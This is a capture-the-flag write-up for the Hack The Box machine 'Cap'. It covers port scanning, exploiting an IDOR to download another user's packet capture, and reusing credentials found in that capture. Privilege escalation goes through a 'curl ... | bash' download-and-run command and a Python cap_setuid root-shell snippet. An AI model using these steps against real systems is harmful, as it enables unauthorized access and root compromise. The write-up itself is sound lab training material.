---
layout: guide
title: "Cap Writeup - HTB"
topics:
  - nmap
  - ftp
  - wireshark
  - ssh
  - linpeas
  - privilege escalation
  - vulnerability exploitation
  - enumeration
difficulty: beginner
featured: true
last_updated: 2025-09-10
terminal_title: xoelrdgz@github:~/guides/cap-writeup
terminal_path: ~/guides/cap-writeup
terminal_command: cat guide.md
---

Machine Info by HTB: Cap is an easy difficulty Linux machine running an HTTP server that performs administrative functions including performing network captures. Improper controls result in Insecure Direct Object Reference (IDOR) giving access to another user's capture. The capture contains plaintext credentials and can be used to gain foothold. A Linux capability is then leveraged to escalate to root.

## Enumeration

We start the enumeration phase by performing a very extensive `nmap` scan.

```bash
nmap -sCV -A -p- -T4 10.10.10.245
```

![Nmap scan results showing open ports 21 (FTP), 22 (SSH), and 80 (HTTP) on the target machine](/assets/cap/scan.png){:loading="lazy"}

We can see here that we have 3 open ports with 3 key services running on them. We will see if we can take something interesting from any of them.

### FTP

![FTP connection attempt showing login failure, indicating anonymous login is disabled](/assets/cap/ftp.png){:loading="lazy"}

As login fails we can conclude that anonymous login is disabled.

### HTTP

If we access `10.10.10.245` we can see a dashboard, on `/ip` and `/netstat` we can see the output of these commands. So we have here an interesting point.

![Web dashboard interface showing network security monitoring panel with various metrics](/assets/cap/dashboard.png){:loading="lazy"}

![Netstat output page displaying active network connections and listening ports](/assets/cap/netstat.png){:loading="lazy"}

On `http://10.10.10.245/data/2` we have a very clear Insecure Direct Object Reference (IDOR), if we try to access `/0` we can get real data from another user and download it.

![IDOR vulnerability exploitation accessing data endpoint 0 showing downloadable pcap file](/assets/cap/data_0.png){:loading="lazy"}

This gives us the file `0.pcap`. So a packet capture file that we can analyze with Wireshark.

## Foothold

![Wireshark packet analysis revealing FTP credentials in cleartext: username nathan and password](/assets/cap/wireshark.png){:loading="lazy"}

We found some unencrypted traffic with the `FTP` credentials `nathan Buck3tH4TF0RM3!`. If we access the `FTP` server with these credentials we can access the following flag:

![FTP session with nathan credentials showing user.txt flag file in home directory](/assets/cap/ftp_file.png){:loading="lazy"}

We can try to use the same credentials with `SSH` as this is a common mispractice:

![Successful SSH login as nathan user using the same credentials found in FTP traffic](/assets/cap/ssh.png){:loading="lazy"}

Bingo, we are inside the host.

## Privilege Escalation

Now that we are inside we'll use the `linpeas.sh` script to see possible Privilege Escalation vectors. We have to open an HTTP server with `sudo python3 -m http.server 80` (Has to be on the same location that our script). And then we execute `curl http://10.10.14.50/linpeas.sh | bash` on the target machine (IP is our HTB VPN IP).

![Linpeas output highlighting cap_setuid capability on Python 3.8 binary as privilege escalation vector](/assets/cap/linpeas.png){:loading="lazy"}

If we focus on orange and red alerts (95% vectors) we found that this machine is vulnerable to CVE-2021-3560 and /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip.

After reviewing both vulnerabilities we can conclude that the Python one is way easier to exploit that CVE-2021-3560. If we see the documentation we can see that `cap_setuid` allows the process to gain setuid priveleges without being root. So this allows us to switch uid to 0 (root uid).

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

Executing this commands on python3.8 will have this effect:

![Terminal showing successful privilege escalation to root user via Python cap_setuid exploit](/assets/cap/root.png){:loading="lazy"}

We have gained root access and found both flags.
